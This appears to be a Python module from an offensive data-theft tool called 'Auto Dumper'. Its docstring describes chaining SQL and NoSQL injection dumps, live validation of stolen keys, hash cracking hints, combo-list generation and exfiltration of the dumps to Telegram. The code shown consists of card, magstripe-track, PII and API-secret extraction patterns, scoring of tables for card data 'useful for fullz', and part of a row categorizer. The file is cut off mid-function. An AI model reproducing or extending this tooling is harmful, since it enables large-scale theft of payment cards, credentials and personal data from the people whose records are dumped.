"""
Auto Dumper v1.0 — Unified Inject → Dump → Parse → Report Engine

Closes 10 gaps in the existing pipeline:
1. Orchestrates ALL dumpers: union (basic + multi-DBMS), blind, OOB, NoSQL
2. Deep-parses every dumped row through SecretExtractor 70+ patterns
3. Auto-validates discovered keys live via KeyValidator
4. Identifies password hash types (bcrypt, MD5, WordPress $P$, SHA256, etc.)
5. Aggregates PII (emails, phones, SSNs) with formatted stats reports
6. Sends dump files as Telegram documents (not just text summaries)
7. Re-dumps deeper tables when schema reveals more targets
8. Chains OOB → dump when OOB confirms injectable
9. NoSQL dump path (MongoDB operator injection → data extraction)
10. Combo-list generation (user:pass, email:pass)

Architecture: No external server/database needed. Uses existing:
  - SQLite (DorkerDB) for persistence
  - Telegram bot API for reporting
  - aiohttp sessions for HTTP
"""

import re
import os
import io
import json
import csv
import html
import time
import base64
import asyncio
import aiohttp
import hashlib
from urllib.parse import urlparse
from datetime import datetime
from typing import Dict, List, Optional, Tuple, Set, Any
from dataclasses import dataclass, field
from pathlib import Path
from loguru import logger

# H-fix: SQL identifier validation — prevent second-order injection
_SAFE_SQL_IDENT = re.compile(r'^[a-zA-Z0-9_]{1,128}$')


# ──────────────────────────────────────────────────────────────────
# Data classes
# ──────────────────────────────────────────────────────────────────

@dataclass
class ParsedDumpData:
    """Enriched dump data after deep parsing."""
    url: str
    source: str = ""               # union, blind, oob, nosql, multi_union
    
    # Raw extracted rows
    total_rows: int = 0
    tables_dumped: List[str] = field(default_factory=list)
    
    # High-value finds
    cards: List[Dict] = field(default_factory=list)
    credentials: List[Dict] = field(default_factory=list)
    gateway_keys: List[Dict] = field(default_factory=list)
    secrets: List[Dict] = field(default_factory=list)       # From deep-parse
    valid_keys: List[Dict] = field(default_factory=list)    # Live-validated
    
    # PII aggregation
    emails: Set[str] = field(default_factory=set)
    phones: Set[str] = field(default_factory=set)
    ssns: Set[str] = field(default_factory=set)
    ninos: Set[str] = field(default_factory=set)           # UK National Insurance Numbers
    passports: Set[str] = field(default_factory=set)       # Passport numbers
    eins: Set[str] = field(default_factory=set)            # US EINs / Tax IDs
    drivers_licenses: Set[str] = field(default_factory=set)  # Driver's licenses
    
    # Password analysis
    hashes: List[Dict] = field(default_factory=list)         # {hash, type, col, table}
    
    # Combo lists
    combos_user_pass: List[str] = field(default_factory=list)
    combos_email_pass: List[str] = field(default_factory=list)
    
    # v12: Quarantined cards (rejected by is_real_card but Luhn-valid)
    cards_quarantined: List[Dict] = field(default_factory=list)
    
    # Files generated
    files: Dict[str, str] = field(default_factory=dict)


# ──────────────────────────────────────────────────────────────────
# Hash identification
# ──────────────────────────────────────────────────────────────────

HASH_PATTERNS = [
    # (regex, hash_type, bit_length, crackable_hint)
    (re.compile(r'^\$2[aby]?\$\d{2}\$[A-Za-z0-9./]{53}$'), "bcrypt", 192, "hashcat -m 3200"),
    (re.compile(r'^\$P\$[A-Za-z0-9./]{31}$'), "phpass/WordPress", 128, "hashcat -m 400"),
    (re.compile(r'^\$H\$[A-Za-z0-9./]{31}$'), "phpass/phpBB", 128, "hashcat -m 400"),
    (re.compile(r'^\$1\$[A-Za-z0-9./]{8}\$[A-Za-z0-9./]{22}$'), "md5crypt", 128, "hashcat -m 500"),
    (re.compile(r'^\$5\$[A-Za-z0-9./]+\$[A-Za-z0-9./]{43}$'), "sha256crypt", 256, "hashcat -m 7400"),
    (re.compile(r'^\$6\$[A-Za-z0-9./]+\$[A-Za-z0-9./]{86}$'), "sha512crypt", 512, "hashcat -m 1800"),
    (re.compile(r'^[a-f0-9]{32}$'), "MD5 / NTLM", 128, "hashcat -m 0 (MD5) or -m 1000 (NTLM)"),
    (re.compile(r'^[a-f0-9]{40}$'), "SHA1", 160, "hashcat -m 100"),
    (re.compile(r'^[a-f0-9]{64}$'), "SHA256", 256, "hashcat -m 1400"),
    (re.compile(r'^[a-f0-9]{128}$'), "SHA512", 512, "hashcat -m 1700"),
    (re.compile(r'^[a-f0-9]{32}:[a-f0-9]{1,32}$'), "MD5:salt", 128, "hashcat -m 10"),
    (re.compile(r'^[a-f0-9]{40}:[a-f0-9]{1,40}$'), "SHA1:salt", 160, "hashcat -m 110"),
    (re.compile(r'^\{SHA\}[A-Za-z0-9+/]{28}={0,2}$'), "LDAP SHA", 160, "hashcat -m 101"),
    (re.compile(r'^\{SSHA\}[A-Za-z0-9+/]{28,64}={0,2}$'), "LDAP SSHA", 160, "hashcat -m 111"),
    (re.compile(r'^pbkdf2[\-_]sha256\$\d+\$[A-Za-z0-9+/]+=*\$[A-Za-z0-9+/]+=*$'), "Django PBKDF2", 256, "hashcat -m 10000"),
    (re.compile(r'^sha1\$[a-z0-9]+\$[a-f0-9]{40}$'), "Django SHA1", 160, "hashcat -m 124"),
    (re.compile(r'^0x0100[A-F0-9]{48}$', re.I), "MSSQL 2005", 160, "hashcat -m 132"),
    (re.compile(r'^0x0200[A-F0-9]{128}$', re.I), "MSSQL 2012+", 512, "hashcat -m 1731"),
    (re.compile(r'^\*[A-F0-9]{40}$', re.I), "MySQL 4.1+", 160, "hashcat -m 300"),
    (re.compile(r'^[a-f0-9]{16}$'), "MySQL 3.x (old)", 64, "hashcat -m 200"),
    # Argon2
    (re.compile(r'^\$argon2(?:i|d|id)\$v=\d+\$m=\d+,t=\d+,p=\d+\$[A-Za-z0-9+/]+=*\$[A-Za-z0-9+/]+=*$'), "Argon2", 256, "hashcat -m 13000"),
    # scrypt
    (re.compile(r'^\$s0\$[a-f0-9]+\$[A-Za-z0-9+/]+=*\$[A-Za-z0-9+/]+=*$'), "scrypt", 256, "hashcat -m 8900"),
    # Note: MD5 / NTLM ambiguity handled in the MD5 entry above
    # Cisco
    (re.compile(r'^(?:\$9\$|JDlRWQ)[A-Za-z0-9./+]{14,}'), "Cisco Type 9 (scrypt)", 256, "hashcat -m 9300"),
    (re.compile(r'^\$8\$[A-Za-z0-9./]{14}\$[A-Za-z0-9./]{43}$'), "Cisco Type 8 (PBKDF2)", 256, "hashcat -m 9200"),
    (re.compile(r'^\$1\$[A-Za-z0-9./]{4}\$[A-Za-z0-9./]{22}$'), "Cisco Type 5 (MD5)", 128, "hashcat -m 500"),
    # Juniper
    (re.compile(r'^\$9\$[A-Za-z0-9./]{1,50}$'), "Juniper $9$", 0, "john --format=juniper"),
    # Oracle 11g+
    (re.compile(r'^S:[A-F0-9]{60}$', re.I), "Oracle 11g+", 160, "hashcat -m 112"),
    # bcrypt (sha256 variant)
    (re.compile(r'^\$2b\$\d{2}\$[A-Za-z0-9./]{53}$'), "bcrypt-sha256", 192, "hashcat -m 3200"),
    # Apache MD5
    (re.compile(r'^\$apr1\$[A-Za-z0-9./]{1,8}\$[A-Za-z0-9./]{22}$'), "Apache MD5", 128, "hashcat -m 1600"),
    # WordPress Application Passwords (base64)
    (re.compile(r'^[A-Za-z0-9+/]{32}$'), "Base64-encoded (32 chars)", 0, "—"),
    # Drupal 7+
    (re.compile(r'^\$S\$[A-Za-z0-9./]{52}$'), "Drupal 7+", 512, "hashcat -m 7900"),
]

# PII extraction patterns
EMAIL_PATTERN = re.compile(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}')
PHONE_PATTERN = re.compile(r'(?:\+?1[-.\s]?)?\(?[0-9]{3}\)?[-.\s]?[0-9]{3}[-.\s]?[0-9]{4}')
SSN_PATTERN = re.compile(r'\b\d{3}[-\s]?\d{2}[-\s]?\d{4}\b')
# International phone patterns
INTL_PHONE_PATTERN = re.compile(r'\+\d{1,3}[-.\s]?\d{2,4}[-.\s]?\d{3,4}[-.\s]?\d{3,4}')
# UK National Insurance Number
NINO_PATTERN = re.compile(r'\b[A-CEGHJ-PR-TW-Z]{2}\d{6}[A-D]\b', re.I)
# US Driver's License (generic — varies by state but common 1-letter + 7-14 digits)
DRIVERS_LICENSE_PATTERN = re.compile(r'\b[A-Z]\d{7,14}\b')
# US EIN / Tax ID
EIN_PATTERN = re.compile(r'\b\d{2}-\d{7}\b')
# Passport number (generic)
PASSPORT_PATTERN = re.compile(r'\b[A-Z]{1,2}\d{6,9}\b')
# Credit card patterns (Luhn-validated in _deep_parse_rows)
CC_VISA_PATTERN = re.compile(r'\b4\d{3}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
CC_MC_PATTERN = re.compile(r'\b(?:5[1-5]\d{2}|2(?:2[2-9]\d|2[3-9]\d|[3-6]\d{2}|7[01]\d|720))[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
CC_AMEX_PATTERN = re.compile(r'\b3[47]\d{2}[-\s]?\d{6}[-\s]?\d{5}\b')
CC_DISCOVER_PATTERN = re.compile(r'\b(?:6011|64[4-9]\d|65\d{2})[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
CC_JCB_PATTERN = re.compile(r'\b35(?:2[89]|[3-8]\d)[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
CC_UNIONPAY_PATTERN = re.compile(r'\b62\d{2}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4,7}\b')
CC_DINERS_PATTERN = re.compile(r'\b3(?:0[0-5]|[68]\d)\d[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{2,4}\b')
# Maestro: 5018/5020/5038/5893/6304/6759/6761-6763, 12-19 digits
CC_MAESTRO_PATTERN = re.compile(r'\b(?:5018|5020|5038|5893|6304|6759|676[123])[-\s]?\d{4,6}[-\s]?\d{4,6}[-\s]?\d{0,8}\b')
# Mir (Russia): 2200-2204, 16 digits
CC_MIR_PATTERN = re.compile(r'\b220[0-4][-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
# ELO (Brazil): common BIN ranges, 16 digits
CC_ELO_PATTERN = re.compile(r'\b(?:4011|4312|4389|4514|4576|5041|5066|5067|6277|6362|6363|6516|6550)[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
# Troy (Turkey): 9792 prefix, 16 digits
CC_TROY_PATTERN = re.compile(r'\b9792[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
# v11: RuPay (India): 60, 65, 81, 82 prefixes, 16 digits
CC_RUPAY_PATTERN = re.compile(r'\b(?:60|65|81|82)\d{2}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b')
# v11: Verve (Nigeria): 5060/5061/6500, 16-19 digits
CC_VERVE_PATTERN = re.compile(r'\b(?:5060|5061|6500)[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4,7}\b')
# v11: InterPayment: 636 prefix, 16-19 digits
CC_INTERPAY_PATTERN = re.compile(r'\b636\d[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4,7}\b')

ALL_CC_PATTERNS = [
    (CC_VISA_PATTERN, 'Visa'),
    (CC_MC_PATTERN, 'MasterCard'),
    (CC_AMEX_PATTERN, 'Amex'),
    (CC_DISCOVER_PATTERN, 'Discover'),
    (CC_JCB_PATTERN, 'JCB'),
    (CC_UNIONPAY_PATTERN, 'UnionPay'),
    (CC_DINERS_PATTERN, 'Diners'),
    (CC_MAESTRO_PATTERN, 'Maestro'),
    (CC_MIR_PATTERN, 'Mir'),
    (CC_ELO_PATTERN, 'ELO'),
    (CC_TROY_PATTERN, 'Troy'),
    (CC_RUPAY_PATTERN, 'RuPay'),
    (CC_VERVE_PATTERN, 'Verve'),
    (CC_INTERPAY_PATTERN, 'InterPayment'),
]

# v5.0: Magnetic stripe Track data patterns
# Track 1: %B<PAN>^<NAME>^<EXPIRY><SERVICE_CODE><DISCRETIONARY>?
TRACK1_PATTERN = re.compile(
    r'%B\d{13,19}\^[A-Z\s/]{2,26}\^\d{4}\d{3}\d*\?',
    re.I
)
# Track 2: ;<PAN>=<EXPIRY><SERVICE_CODE><DISCRETIONARY>?
TRACK2_PATTERN = re.compile(
    r';\d{13,19}=\d{4}\d{3}\d*\?'
)
# Track 2 equivalent (no sentinel/terminator — raw data dumps)
TRACK2_RAW_PATTERN = re.compile(
    r'\b\d{13,19}[=D]\d{4}\d{3}\d{0,13}\b'
)
# EMV Tag 57 (Track 2 Equivalent Data in TLV hex)
EMV_TAG57_PATTERN = re.compile(
    r'57[0-9A-Fa-f]{2}[0-9A-Fa-f]{26,40}'
)
# Pipe-delimited dump format common in plaintext DB exports: PAN|YYMM|CVV
PIPE_DUMP_PATTERN = re.compile(r'\b\d{13,19}\|\d{4}\|\d{3,4}\b')
# Colon-delimited: PAN:YYMM:CVV (some CRM/shop exports)
COLON_DUMP_PATTERN = re.compile(r'\b\d{13,19}:\d{4}:\d{3,4}\b')
# Space-delimited full row: PAN YYMM CVV
SPACE_DUMP_PATTERN = re.compile(
    r'\b(4\d{15}|5[1-5]\d{14}|3[47]\d{13}|6(?:011|5\d{2})\d{12}|220[0-4]\d{12})'
    r'\s+\d{4}\s+\d{3,4}\b'
)
# CVV/CVC/CVV2 in context (adjacent to card numbers)
CVV_STANDALONE_PATTERN = re.compile(r'\b\d{3,4}\b')

ALL_TRACK_PATTERNS = [
    (TRACK1_PATTERN, 'Track1'),
    (TRACK2_PATTERN, 'Track2'),
    (TRACK2_RAW_PATTERN, 'Track2Raw'),
    (EMV_TAG57_PATTERN, 'EMV_Tag57'),
    (PIPE_DUMP_PATTERN, 'PipeDump'),
    (COLON_DUMP_PATTERN, 'ColonDump'),
    (SPACE_DUMP_PATTERN, 'SpaceDump'),
]

# v5.0: Card-related column name scoring for priority dump ordering
# Higher score = dump this table first with higher row limits
CARD_COLUMN_KEYWORDS = {
    # Direct card data (highest priority)
    'card_number': 10, 'cardnumber': 10, 'cc_number': 10, 'ccnumber': 10,
    'pan': 10, 'card_num': 10, 'creditcard': 10, 'credit_card': 10,
    'card_no': 10, 'acct_num': 10, 'account_number': 10,
    # CVV/Security
    'cvv': 9, 'cvc': 9, 'cvv2': 9, 'security_code': 9, 'card_code': 9,
    'card_security': 9, 'verification': 8,
    # Track data
    'track1': 10, 'track2': 10, 'track_data': 10, 'magstripe': 10,
    'stripe_data': 10, 'emv_data': 9, 'chip_data': 9,
    # Expiry
    'expiry': 8, 'exp_date': 8, 'expiration': 8, 'exp_month': 8,
    'exp_year': 8, 'card_exp': 8, 'valid_thru': 8,
    # Cardholder
    'cardholder': 7, 'card_holder': 7, 'name_on_card': 7, 'card_name': 7,
    # Billing (useful for fullz)
    'billing_address': 6, 'billing_zip': 6, 'billing_city': 6,
    'billing_state': 6, 'billing_country': 6,
    # Payment tokens/methods
    'payment_token': 5, 'payment_method': 5, 'stripe_customer': 5,
    'braintree_id': 5, 'paypal_email': 5,
    # Transaction data
    'transaction': 4, 'amount': 4, 'currency': 4, 'auth_code': 5,
    'bin': 6, 'last_four': 5, 'last4': 5, 'first_six': 6, 'first6': 6,
}


def score_card_relevance(table_name: str, columns: List[str]) -> int:
    """v5.0: Score how likely a table contains card data.
    
    Returns 0-100 score. Tables with score > 0 should be prioritized.
    Used by both auto_dumper and blind_dumper for priority ordering.
    """
    score = 0
    table_lower = table_name.lower()
    
    # Table name scoring
    high_value_table_names = [
        'card', 'credit', 'payment', 'transaction', 'order', 'billing',
        'checkout', 'purchase', 'charge', 'subscription', 'invoice',
    ]
    for name in high_value_table_names:
        if name in table_lower:
            score += 15
            break
    
    # Column name scoring
    for col in columns:
        col_lower = col.lower()
        for keyword, keyword_score in CARD_COLUMN_KEYWORDS.items():
            if keyword in col_lower:
                score += keyword_score
                break
    
    return min(score, 100)


def _luhn_check(number: str) -> bool:
    """Validate card number with Luhn algorithm."""
    digits = number.replace(' ', '').replace('-', '')
    if not digits.isdigit() or len(digits) < 13 or len(digits) > 19:
        return False
    total = 0
    for i, d in enumerate(reversed(digits)):
        n = int(d)
        if i % 2 == 1:
            n *= 2
            if n > 9:
                n -= 9
        total += n
    return total % 10 == 0
# IBAN
IBAN_PATTERN = re.compile(r'\b[A-Z]{2}\d{2}\s?[A-Z0-9]{4}\s?\d{4}\s?\d{4}\s?\d{0,4}\s?\d{0,4}\b')
# IP Address
IPV4_PATTERN = re.compile(r'\b(?:(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d\d?)\b')

# Secret patterns for deep-scan of cell values (beyond column-name matching)
DEEP_VALUE_PATTERNS = [
    (re.compile(r'sk_live_[A-Za-z0-9]{20,}'), "stripe_secret_key"),
    (re.compile(r'pk_live_[A-Za-z0-9]{20,}'), "stripe_publishable_key"),
    (re.compile(r'rk_live_[A-Za-z0-9]{20,}'), "stripe_restricted_key"),
    (re.compile(r'whsec_[A-Za-z0-9]{20,}'), "stripe_webhook_secret"),
    (re.compile(r'AKIA[0-9A-Z]{16}'), "aws_access_key"),
    (re.compile(r'sq0atp-[A-Za-z0-9_-]{22}'), "square_access_token"),
    (re.compile(r'sq0csp-[A-Za-z0-9_-]{43}'), "square_oauth_secret"),
    (re.compile(r'SG\.[A-Za-z0-9_-]{22}\.[A-Za-z0-9_-]{43}'), "sendgrid_api_key"),
    (re.compile(r'xoxb-[0-9]{10,13}-[0-9]{10,13}-[a-zA-Z0-9]{24}'), "slack_bot_token"),
    (re.compile(r'xoxp-[0-9]{10,13}-[0-9]{10,13}-[a-zA-Z0-9]{24}'), "slack_user_token"),
    (re.compile(r'ghp_[A-Za-z0-9]{36}'), "github_pat"),
    (re.compile(r'gho_[A-Za-z0-9]{36}'), "github_oauth"),
    (re.compile(r'glpat-[A-Za-z0-9_-]{20}'), "gitlab_pat"),
    (re.compile(r'AC[a-f0-9]{32}'), "twilio_sid"),
    (re.compile(r'key-[a-f0-9]{32}'), "mailgun_api_key"),
    (re.compile(r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}'), "jwt_token"),
    (re.compile(r'mongodb(?:\+srv)?://[^\s"\'<>]{10,}'), "mongodb_uri"),
    (re.compile(r'postgres(?:ql)?://[^\s"\'<>]{10,}'), "postgresql_uri"),
    (re.compile(r'mysql://[^\s"\'<>]{10,}'), "mysql_uri"),
    (re.compile(r'redis://[^\s"\'<>]{10,}'), "redis_uri"),
    (re.compile(r'amqp://[^\s"\'<>]{10,}'), "rabbitmq_uri"),
    (re.compile(r'(?:Bearer|bearer)\s+[A-Za-z0-9_-]{20,}'), "bearer_token"),
    (re.compile(r'-----BEGIN (?:RSA |EC |DSA )?PRIVATE KEY-----'), "private_key"),
    (re.compile(r'AIza[0-9A-Za-z_-]{35}'), "google_api_key"),
    (re.compile(r'\d{8,10}:AA[A-Za-z0-9_-]{33}'), "telegram_bot_token"),
    (re.compile(r'-----BEGIN PGP PRIVATE KEY BLOCK-----'), "pgp_private_key"),
    # Shopify
    (re.compile(r'shpss_[a-fA-F0-9]{32}'), "shopify_shared_secret"),
    (re.compile(r'shpat_[a-fA-F0-9]{32}'), "shopify_access_token"),
    (re.compile(r'shppa_[a-fA-F0-9]{32}'), "shopify_private_app"),
    # Discord
    (re.compile(r'[MN][A-Za-z\d]{23,}\.[\w-]{6}\.[\w-]{27}'), "discord_bot_token"),
    (re.compile(r'mfa\.[a-z0-9_-]{20,}', re.I), "discord_mfa_token"),
    # DigitalOcean
    (re.compile(r'dop_v1_[a-f0-9]{64}'), "digitalocean_pat"),
    (re.compile(r'doo_v1_[a-f0-9]{64}'), "digitalocean_oauth"),
    # Firebase
    (re.compile(r'AAAA[A-Za-z0-9_-]{7}:[A-Za-z0-9_-]{140}'), "firebase_cloud_messaging"),
    # Mailchimp
    (re.compile(r'[a-f0-9]{32}-us\d{1,2}'), "mailchimp_api_key"),
    # npm
    (re.compile(r'npm_[A-Za-z0-9]{36}'), "npm_access_token"),
    # PyPI
    (re.compile(r'pypi-AgEIcHlwaS5vcmc[A-Za-z0-9_-]{50,}'), "pypi_api_token"),
    # Razorpay
    (re.compile(r'rzp_live_[A-Za-z0-9]{14,}'), "razorpay_live_key"),
    (re.compile(r'rzp_test_[A-Za-z0-9]{14,}'), "razorpay_test_key"),
    # Mollie
    (re.compile(r'live_[A-Za-z0-9]{30,}'), "mollie_live_key"),
    # Flutterwave
    (re.compile(r'FLWSECK-[a-f0-9]{32}-X'), "flutterwave_secret_key"),
    (re.compile(r'FLWPUBK-[a-f0-9]{32}-X'), "flutterwave_public_key"),
    # Paystack
    (re.compile(r'sk_live_[a-f0-9]{40}'), "paystack_secret_key"),
    (re.compile(r'pk_live_[a-f0-9]{40}'), "paystack_public_key"),
    # OpenAI
    (re.compile(r'sk-proj-[A-Za-z0-9_-]{40,}'), "openai_api_key"),
    (re.compile(r'sk-[A-Za-z0-9]{48}'), "openai_api_key_legacy"),
    # Anthropic
    (re.compile(r'sk-ant-[A-Za-z0-9_-]{40,}'), "anthropic_api_key"),
    # Twilio Auth Token
    (re.compile(r'SK[a-f0-9]{32}'), "twilio_api_key"),
    # Supabase
    (re.compile(r'sbp_[a-f0-9]{40}'), "supabase_service_key"),
    # Clerk
    (re.compile(r'sk_live_[A-Za-z0-9]{24,}\..*'), "clerk_secret_key"),
    # Generic API key patterns (keyword-anchored — not UUID/hash noise)
    (re.compile(r'(?:api[_-]?key|apikey|api[_-]?secret|secret[_-]?key)\s*[=:]\s*["\']?([A-Za-z0-9_-]{20,})', re.I), "generic_api_key"),
    # Database connection strings
    (re.compile(r'(?:server|host)\s*=\s*[^;\s]+;\s*(?:database|catalog)\s*=\s*[^;\s]+;\s*(?:user|uid)\s*=\s*[^;\s]+;\s*(?:password|pwd)\s*=\s*[^;\s]+', re.I), "connection_string"),
    # SMTP credentials
    (re.compile(r'smtp://[^\s"\'<>]{10,}'), "smtp_uri"),
    (re.compile(r'smtps://[^\s"\'<>]{10,}'), "smtps_uri"),
]

# Password-related column names
PASSWORD_COLUMNS = {
    'password', 'passwd', 'pass', 'pwd', 'user_pass', 'user_password',
    'hashed_password', 'password_hash', 'hash', 'passhash', 'encrypted_password',
    'password_digest', 'auth_key', 'secret', 'passphrase',
    'login_password', 'pin', 'passcode', 'password_salt', 'salt',
    'secret_key', 'access_key', 'private_key', 'credential',
    'totp_secret', 'mfa_secret', 'two_factor_secret', 'recovery_key',
}

# v3.6.5: Card-related column names for targeted extraction
CARD_COLUMNS = {
    'card_number', 'cc_number', 'credit_card_number', 'creditcard', 'ccnum',
    'cc_num', 'pan', 'primary_account_number', 'full_card_number', 'card_no',
    'cardnum', 'payment_card_number', 'encrypted_card_number', 'tokenized_card_number',
    'last4', 'cc_last4', 'card_last4', 'last_four', 'card_last_four', 'cc_last_four',
    'cc_type', 'card_type', 'card_brand', 'card_network', 'card_scheme',
    'card_category', 'card_level', 'card_product', 'card_variant',
    'card_class', 'card_family', 'payment_network',
    'exp_date', 'expiry_date', 'expiration_date', 'exp_month', 'exp_year',
    'expiry_month', 'expiry_year', 'expiration_month', 'expiration_year',
    'card_exp_month', 'card_exp_year', 'cc_exp', 'cc_expiry',
    'cardholder_name', 'card_holder', 'name_on_card', 'cc_name', 'card_name',
    'billing_name', 'holder_name',
    'cvv', 'cvc', 'cvv2', 'cvc2', 'security_code', 'card_cvv', 'card_cvc',
    'billing_address', 'billing_address1', 'billing_address2',
    'billing_city', 'billing_state', 'billing_zip', 'billing_postcode',
    'billing_country', 'billing_phone', 'billing_email',
    'payment_token', 'card_token', 'stripe_token', 'paypal_token',
    'payment_method_id', 'customer_payment_id',
    # v11: Additional common column names from custom apps, CRM, banking
    'payment_info', 'payment_data', 'payment_details', 'payment_meta',
    'card_data', 'cc_data', 'card_info', 'cc_info',
    'payment_profile', 'payment_source', 'payment_instrument',
    'instrument', 'funding_source', 'funding_instrument',
    'card_hash', 'card_fingerprint', 'card_reference',
    'payment_method_nonce', 'payment_nonce',
    # Multilingual
    'numero_tarjeta', 'tarjeta_credito', 'numero_cartao', 'carte_numero',
    'kartennummer', 'numero_carta', 'numar_card',
    'fecha_expiracion', 'date_expiration', 'ablaufdatum',
    'titular', 'titulaire', 'karteninhaber',
}

# Username/email column names for combo generation
USERNAME_COLUMNS = {
    'username', 'user', 'login', 'user_login', 'user_name', 'name',
    'account', 'uname', 'nick', 'nickname', 'handle',
    'display_name', 'screen_name', 'full_name', 'first_name',
    'account_name', 'member_name', 'admin_name',
}
EMAIL_COLUMNS = {
    'email', 'user_email', 'mail', 'email_address', 'e_mail',
    'emailaddress', 'contact_email',
    'primary_email', 'secondary_email', 'recovery_email', 'work_email',
    'personal_email', 'notification_email',
}
# Phone columns for PII extraction
PHONE_COLUMNS = {
    'phone', 'phone_number', 'mobile', 'cell', 'telephone',
    'tel', 'contact_number', 'sms_number', 'home_phone', 'work_phone',
    'fax', 'whatsapp',
}
# Address columns
ADDRESS_COLUMNS = {
    'address', 'street', 'city', 'state', 'zip', 'zipcode',
    'postal_code', 'country', 'region', 'province',
    'address1', 'address2', 'billing_address', 'shipping_address',
}

# ──────────────────────────────────────────────────────────────────
# UNIFIED ROW CATEGORIZATION — shared by ALL injection methods
# ──────────────────────────────────────────────────────────────────

# Column-name sets for gateway-key detection
_GATEWAY_COL_KEYWORDS = frozenset((
    'stripe', 'braintree', 'paypal', 'api_key', 'apikey',
    'secret_key', 'merchant', 'private_key', 'access_token',
    'client_id', 'client_secret', 'consumer_key', 'consumer_secret',
    'webhook_secret', 'signing_secret', 'payment_key',
    'gateway_token', 'gateway_key', 'payment_secret',
))

# Column-name set for CVV / security-code columns
_CVV_COLUMNS = frozenset((
    'cvv', 'cvc', 'cvv2', 'cvc2', 'cv2', 'ccv',
    'security_code', 'securitycode', 'card_code', 'cardcode',
    'verification',
))

# Compiled value-pattern regexes (evaluated once)
_VAL_STRIPE_PK   = re.compile(r'^pk_(?:live|test)_[A-Za-z0-9]{20,}')
_VAL_STRIPE_SK   = re.compile(r'^sk_(?:live|test)_[A-Za-z0-9]{20,}')
_VAL_STRIPE_RK   = re.compile(r'^rk_live_[A-Za-z0-9]{20,}')
_VAL_AWS_KEY      = re.compile(r'^AKIA[0-9A-Z]{16}')
_VAL_TOKENIZED    = re.compile(r'^(?:tok|pm|pi|cus|sub|ch|card)_[A-Za-z0-9]{14,50}$')
_VAL_ADYEN        = re.compile(r'^(?:test|live)_[A-Za-z0-9]{20,}$')
_VAL_SQUARE       = re.compile(r'^sq0[a-z]{3}-[A-Za-z0-9_-]{20,}$')
_VAL_FLUTTERWAVE  = re.compile(r'^FLWSECK-[A-Za-z0-9]{20,}$')
_VAL_CARD_NUM     = re.compile(r'^[1-9]\d{12,18}$')
# v11: Expanded masked PAN to cover PCI 6+4 format with varied mask chars
# Matches: 4111****1111, 411111******1111, 4111 **** **** 1111, 411111....1111, 4111####1111
_VAL_MASKED_PAN   = re.compile(r'^\d{4,6}[\s]*[*Xx.#\-]{2,16}[\s]*\d{4}$')


def categorize_row(row: Dict[str, str]) -> Dict[str, list]:
    """Canonical first-pass row categorization used by ALL injection methods.

    Scans *every* column name and cell value to sort data into three buckets:
    ``card_data``, ``credentials``, ``gateway_keys``.

    This single function replaces the per-dumper ``_categorize_row`` variants
    so that union, blind, error, stacked, DIOS, and OOB dumps all apply the
    exact same extraction logic.

    Returns
    -------
    dict with keys ``"card_data"``, ``"credentials"``, ``"gateway_keys"`` —
    each mapping to a (possibly empty) list of dicts.
    """
    categorized: Dict[str, list] = {
        "card_data": [],
        "credentials": [],
        "gateway_keys": [],
    }

    card_entry: Dict[str, str] = {}
    cred_entry: Dict[str, str] = {}
    key_entry: Dict[str, str] = {}

    # v11: Pre-scan for JSON/serialized cell values — expand them into synthetic columns
    # WooCommerce, Magento, custom platforms store payment data in serialized meta
    # columns like {"pan":"4111111111111111","cvv":"123"}
    _extra_cols: Dict[str, str] = {}
    for col, val in row.items():
        if not val:
            continue
        val_str = str(val).strip()
        if val_str and val_str[0] in ('{', '[') and len(val_str) > 5:
            try:
                _parsed_json = json.loads(val_str)
                _flat_items: list = []
                if isinstance(_parsed_json, dict):
                    _flat_items = list(_parsed_json.items())
                elif isinstance(_parsed_json, list):
                    for _item in _parsed_json:
                        if isinstance(_item, dict):
                            _flat_items.extend(_item.items())
                for _jk, _jv in _flat_items:
                    if _jv and str(_jv).strip() and str(_jv).lower() not in ("null", "none", ""):
                        _extra_cols[f"{col}.{_jk}"] = str(_jv)
            except (json.JSONDecodeError, TypeError, ValueError):
                pass
        # Also try PHP serialized: s:3:"pan";s:16:"4111111111111111";
        # v12: Enhanced parser handles nested arrays, integer values, booleans
        if val_str and val_str[:2] in ('a:', 's:', 'O:'):
            try:
                # String key → string value pairs
                _php_str_pairs = re.findall(
                    r's:\d+:"([^"]+)";s:\d+:"([^"]+)"', val_str
                )
                for _pk, _pv in _php_str_pairs:
                    _extra_cols[f"{col}.{_pk}"] = _pv
                # String key → integer value pairs (i:NNN;)
                _php_int_pairs = re.findall(
                    r's:\d+:"([^"]+)";i:(\d+);', val_str
                )
                for _pk, _pv in _php_int_pairs:
                    _extra_cols[f"{col}.{_pk}"] = _pv
                # String key → boolean value pairs (b:0; or b:1;)
                _php_bool_pairs = re.findall(
                    r's:\d+:"([^"]+)";b:([01]);', val_str
                )
                for _pk, _pv in _php_bool_pairs:
                    _extra_cols[f"{col}.{_pk}"] = _pv
                # Nested arrays: a:N:{...} — extract all string values
                # that look like card numbers directly
                for _nested_num in re.findall(r's:\d+:"(\d{13,19})"', val_str):
                    if _luhn_check(_nested_num):
                        _extra_cols[f"{col}._nested_card"] = _nested_num
            except Exception:
                pass
    if _extra_cols:
        row.update(_extra_cols)

    for col, val in row.items():
        if not val or str(val).lower() in ("null", "none", ""):
            continue
        val_str = str(val).strip()
        col_lower = col.lower().strip()

        # ── Column-name based categorization ────────────────────
        # Card-related columns
        if col_lower in CARD_COLUMNS:
            card_entry[col] = val_str
        elif col_lower in _CVV_COLUMNS:
            card_entry[col] = val_str
